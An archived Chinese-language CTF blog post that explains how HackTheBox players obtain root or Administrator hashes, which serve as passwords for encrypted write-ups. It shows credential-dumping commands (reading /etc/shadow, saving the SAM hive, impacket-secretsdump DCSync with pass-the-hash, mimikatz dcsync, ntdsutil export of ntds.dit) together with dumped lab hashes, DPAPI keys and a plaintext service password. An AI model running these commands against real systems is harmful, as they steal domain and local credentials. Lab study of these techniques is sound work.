---
title: What's the hash of HTB WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/04/whats-the-hash-of-htb-writeup
published_at: '2025-04-16'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
- Hash
- impacket-secretdump
- ntdsutil
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:e301fe3c9f70242b8aa2ded1c07da14edc8d424d464c1f62d5b31f57e1ea8c03
---

> **原文标题**：What's the hash of HTB WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/04/whats-the-hash-of-htb-writeup>
> **发布日期**：2025-04-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**如果你是为了拿到文章的 hash 请不要添加我(本人并不会回答)!!!**

## Background

本文参考 mane 的[文章](https://manesec.github.io/2024/07/03/2024/0703-what-is-writeup-hash/),差不多去年这时候认识 mane 的然后也跟他学了很多打 HTB 的技巧,然后 HTB 的那些详细历史可以去他的文章看看,简要来说就是每个人的每台机器的 flag 都是不同的(抓到就被判为 Cheat),然后大部分发在网上的 HTB 的 active machine 的 WriteUp 都是需要加密的(然后大部分都会使用该机器的 `The hash of the root/Administrator user` 当作 pass),然后这里就分为 Linux/Windows 的机器的获取 Hash 的方式

## Linux Machines

很简单的来说就是当你是 root 用户时直接查看 `/etc/shadow` 文件

```bash
root@ssg:~# cat /etc/shadow
root:$y$j9T$qpGVMzY3EEEN7mc8vCa/r0$vyQQ/Jnzax8ldwJp6CLYh3q95Mg0kOmmJUXS4zXL.p0:19779:0:99999:7:::
daemon:*:19579:0:99999:7:::
......
```

所以 hash 就是 `$y$j9T$qpGVMzY3EEEN7mc8vCa/r0$vyQQ/Jnzax8ldwJp6CLYh3q95Mg0kOmmJUXS4zXL.p0`,然后就用这个进行加密

## Windows Machines

Windows 的就分为两种情况,一种是本身就是 DC 的机器,一种是本身不是 DC 的机器(可能是工作站,加了域控的 win10,或者是普通的 win10)

### Non-DC Machine

对于非域控机器我们可以导出注册表然后用 `impacket-secretdump` 导出

```powershell
reg save hklm\system system
reg save hklm\sam sam
```

```bash
$ impacket-secretsdump -sam sam -system system LOCAL -history
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Target system bootKey: 0xad7915b8e6d4f9ee383a5176349739e3
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:686d56296249595a2bc3d7a8807958ad:::
```

然后前半部分的几乎是固定的于是我们这里会用后半部分来加密文章,这里就是用 `686d56296249595a2bc3d7a8807958ad` 来加密

### DC Machine

域控机器的 hash 会放在 ntds.dit 里面,那你有管理员权限那肯定就是可以导出,可以参考这个文章

<https://www.ired.team/offensive-security/credential-access-and-credential-dumping/dumping-hashes-from-sam-registry>

#### mimikatz

参考此文:

<https://pentestlab.blog/2018/07/04/dumping-domain-password-hashes/>

```powershell
mimikatz# lsadump::dcsync /domain:pentestlab.local /user:administrator
```

#### Use impacket-secretsdump to DCSync

参考此文:

<https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync>

```bash
# using a plaintext password
impacket-secretsdump -outputfile 'something' 'DOMAIN'/'USER':'PASSWORD'@'DOMAINCONTROLLER'

# with Pass-the-Hash
impacket-secretsdump -outputfile 'something' -hashes 'LMhash':'NThash' 'DOMAIN'/'USER'@'DOMAINCONTROLLER'

# with Pass-the-Ticket
impacket-secretsdump -k -outputfile 'something' 'DOMAIN'/'USER'@'DOMAINCONTROLLER'
```

如果是 ZeroLogon 还可以打 ntlmrelay(上面文章有细写)

#### Use ntdsutil to export

参考此文:

<https://www.ired.team/offensive-security/credential-access-and-credential-dumping/ntds.dit-enumeration>

可以用该命令把 ntds.dit 保存到 `/temp` 目录,然后下载下来就行

```powershell
powershell "ntdsutil.exe 'ac i ntds' 'ifm' 'create full c:\temp' q q"
```

下载完的文件结构正常是这样的

```bash
┌──(z3n1th㉿HackTheBox)-[~/Desktop/HackTheBox/TheFrizz]
└─$ tree ntds
ntds
├── Active Directory
│   ├── ntds.dit
│   └── ntds.jfm
└── registry
    ├── SECURITY
    └── SYSTEM

3 directories, 4 files
```

那我们就可以用 `impacket-secretsdump` 了

```bash
impacket-secretsdump -system SYSTEM -security SECURITY -ntds ntds.dit local
```

一般有 ntds.dit 和 system 就也足够了,有 security 会额外提取 `LSA Secrets` 和 `Cached Logon Credentials` 和`Service Credentials`：

```
1.LSA Secrets：
$MACHINE.ACC:计算机账户密码的加密值（明文是 hex 格式的加密密文 + NTLM hash）
DPAPI_SYSTEM:Data Protection API 的 master keys（dpapi_machinekey 和 dpapi_userkey）
NL$KM：Netlogon 服务用的机密密钥,可以用于离线解密 cached credentials（NL$）等用途

2.Cached Logon Credentials（如存在）:
缓存的登录凭据，例如用户在机器上离线登录时保存在注册表中的 hash 值（domain\username:hash）

3.服务凭据（Service Credentials）:
_SC_Apache2.4
(Unknown User):BananaB0at!!@
意味着某些服务（如 Apache、MySQL）存储在注册表中的明文密码被提取出来。
```

PS:关于 DPAPI 的 key 的一些使用和解密在我的另一篇[文章](https://z3n1th1.com/2025/03/2025-software-system-competition-writeup/#dc_forensics3)有写到

```bash
$ impacket-secretsdump -system ntds/registry/SYSTEM -security ntds/registry/SECURITY -ntds ntds/Active\ Directory/ntds.dit LOCAL
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x02a7ae01010ecbfb70406e489a435ec7
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
$MACHINE.ACC:plain_password_hex:af1dca648bbc9a91f3ccbe1a8bb8b366d9eec7ae71715a09578e6f423c872550a79fc04c163699500a1612540926a26ef36a1fda8478c5ae7c70dafcdd629d1d95b85a37e1242edd803ba9dbc702d3270f3fdc561d3a73cd4749382bfac1220eeec147c9fea8582218ad3680943852564c344adefc87ab3d21d0b6e92ae3e8c6266d9ed9db2d6c3a20096244110c6278340d8357b45912fbc9285115c4cde386ba1004e5e57a170073a4d1f57d4f6b82220f359f5e962e2010633e52549b48db58dda4581d01b9b9b0651ca42cdb147faf61e718b286e8e32196655965dd42b1af3e411d451d705ab3f5e9698573bd49
$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:04b0cbdc4a8d43605f45f881f07054a2
[*] DPAPI_SYSTEM
dpapi_machinekey:0x6c569e111284308ee3eab025d91feccdbf2c05ad
dpapi_userkey:0x29cc651b270566d1903855dba8f2b9a80364e55c
[*] NL$KM
 0000   1F 7C 2F D4 B2 DB 4E A7  CD 37 51 53 E5 2B C6 BE   .|/...N..7QS.+..
 0010   7F F6 11 AB D2 4F 96 88  34 06 4E E2 CC 76 6E B7   .....O..4.N..vn.
 0020   8C 38 97 B0 D7 53 A3 5A  61 38 80 A3 AF 87 F3 C3   .8...S.Za8......
 0030   41 D6 93 F8 D5 48 86 D1  D7 8D 33 23 EF 63 FF 13   A....H....3#.c..
NL$KM:1f7c2fd4b2db4ea7cd375153e52bc6be7ff611abd24f968834064ee2cc766eb78c3897b0d753a35a613880a3af87f3c341d693f8d54886d1d78d3323ef63ff13
[*] _SC_Apache2.4
(Unknown User):BananaB0at!!@
[*] _SC_mysql
(Unknown User):BananaB0at!!@
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 803ece9e33bc21ef223c339ccb5a1d3a
[*] Reading and decrypting hashes from ntds/Active Directory/ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c457b5f1c315bef53b9cabc92e993d0b:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
FRIZZDC$:1000:aad3b435b51404eeaad3b435b51404ee:04b0cbdc4a8d43605f45f881f07054a2:::
......

$ impacket-secretsdump -system ntds/registry/SYSTEM -ntds ntds/Active\ Directory/ntds.dit LOCAL
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x02a7ae01010ecbfb70406e489a435ec7
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 803ece9e33bc21ef223c339ccb5a1d3a
[*] Reading and decrypting hashes from ntds/Active Directory/ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c457b5f1c315bef53b9cabc92e993d0b:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
FRIZZDC$:1000:aad3b435b51404eeaad3b435b51404ee:04b0cbdc4a8d43605f45f881f07054a2:::
......
```
